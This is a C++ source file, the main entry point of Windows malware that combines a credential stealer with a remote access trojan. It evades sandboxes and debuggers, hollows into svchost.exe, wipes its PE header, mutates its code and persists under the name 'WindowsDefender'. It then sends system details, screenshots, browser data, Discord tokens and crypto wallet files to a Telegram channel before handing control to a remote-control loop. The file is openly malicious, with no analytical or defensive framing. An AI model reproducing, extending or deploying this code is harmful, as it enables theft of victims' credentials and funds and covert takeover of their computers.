#include <windows.h>
#include <fstream>
#include <filesystem>
#include <thread>

#include "util/xstr.hpp"
#include "util/antidebug.hpp"
#include "util/sandbox.hpp"
#include "util/hollow.hpp"
#include "util/pe_wipe.hpp"
#include "util/selfmod.hpp"
#include "util/persist.hpp"
#include "util/telegram.hpp"
#include "stealer/browser.hpp"
#include "stealer/discord_token.hpp"
#include "stealer/crypto_wallet.hpp"
#include "stealer/system_info.hpp"
#include "stealer/screenshot.hpp"
#include "rat/rat.hpp"

namespace fs = std::filesystem;

static const std::string PNAME() { return XS("WindowsDefender"); }

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {

    // Layer 1 — Anti-sandbox
    if (is_sandbox()) { Sleep(10 * 60 * 1000); return 0; }

    // Layer 2 — Anti-debug loop
    antidebug_loop();

    // Layer 3 — Process hollow dans svchost
    char self_path[MAX_PATH];
    GetModuleFileNameA(nullptr, self_path, MAX_PATH);
    std::string sp = self_path;
    if (sp.find(XS("svchost")) == std::string::npos) {
        auto payload = hollow::load_self();
        if (hollow::hollow_into(XS("C:\\Windows\\System32\\svchost.exe"), payload))
            return 0;
    }

    // Layer 4 — PE header wipe
    wipe_pe_header();

    // Layer 5 — .text mutation
    mutate_text_section();

    // Layer 6 — Persistence
    std::string pname = PNAME();
    if (!persist::is_installed(pname))
        persist::install_to_appdata(pname);

    // Stealer
    auto sys = stealer::collect_system_info();
    tg::send_message(XS("🆕 <b>New victim</b>\n") + stealer::format_system_info(sys));

    {
        std::string scr = stealer::take_screenshot();
        if (!scr.empty()) {
            tg::send_photo(scr, XS("🖥️ Screenshot"));
            fs::remove(scr);
        }
    }

    {
        auto browsers = stealer::steal_all_browsers();
        std::string dump = stealer::export_browser_data(browsers);
        if (!dump.empty()) {
            fs::path tmp = fs::temp_directory_path() / XS("br.txt");
            { std::ofstream f(tmp); f << dump; }
            tg::send_file(tmp.string(), XS("🌐 Browsers"));
            fs::remove(tmp);
        }
    }

    {
        auto tokens = stealer::steal_discord_tokens();
        if (!tokens.empty()) {
            std::string dump = stealer::format_discord_tokens(tokens);
            fs::path tmp = fs::temp_directory_path() / XS("dc.txt");
            { std::ofstream f(tmp); f << dump; }
            tg::send_file(tmp.string(), XS("💬 Discord"));
            fs::remove(tmp);
        }
    }

    {
        auto wallets = stealer::steal_crypto_wallets();
        for (auto& w : wallets)
            if (fs::exists(w.filepath))
                tg::send_file(w.filepath, XS("💰 ") + w.wallet_name);
    }

    // RAT loop
    rat::run_loop();
    return 0;
}